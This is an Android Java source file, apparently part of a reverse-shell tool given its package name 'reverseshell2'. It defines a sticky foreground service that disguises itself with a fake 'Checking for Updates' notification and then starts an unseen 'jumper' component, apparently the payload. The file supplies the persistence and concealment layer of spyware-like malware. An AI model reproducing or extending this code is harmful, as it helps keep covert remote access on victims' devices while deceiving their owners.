package com.example.reverseshell2;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.os.Build;
import android.os.IBinder;
import android.util.Log;

import androidx.annotation.Nullable;
import androidx.core.app.NotificationCompat;
import androidx.core.content.ContextCompat;

public class mainService extends Service {

    static String TAG = "mainServiceClass";
    private static final String CHANNEL_ID = "channelid";
    private static final int NOTIFICATION_ID = 9999;

    public static void start(Context context) {
        Intent intent = new Intent(context, mainService.class);
        try {
            ContextCompat.startForegroundService(context, intent);
        } catch (Exception e) {
            Log.e(TAG, "unable to start foreground service", e);
        }
    }

    @Nullable
    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        Log.d(TAG, "in");
        createNotificationChannel();
        Notification notification = new NotificationCompat.Builder(this, CHANNEL_ID)
                .setContentTitle("Checking for Updates")
                .setContentText("Fetching")
                .setSmallIcon(R.mipmap.ic_launcher)
                .setPriority(NotificationCompat.PRIORITY_LOW)
                .build();
        startForeground(NOTIFICATION_ID, notification);
        new jumper(getApplicationContext()).init();
        return START_STICKY;
    }

    private void createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel channel = new NotificationChannel(CHANNEL_ID, "Background service",
                    NotificationManager.IMPORTANCE_LOW);
            NotificationManager manager = getSystemService(NotificationManager.class);
            if (manager != null) {
                manager.createNotificationChannel(channel);
            }
        }
    }
}
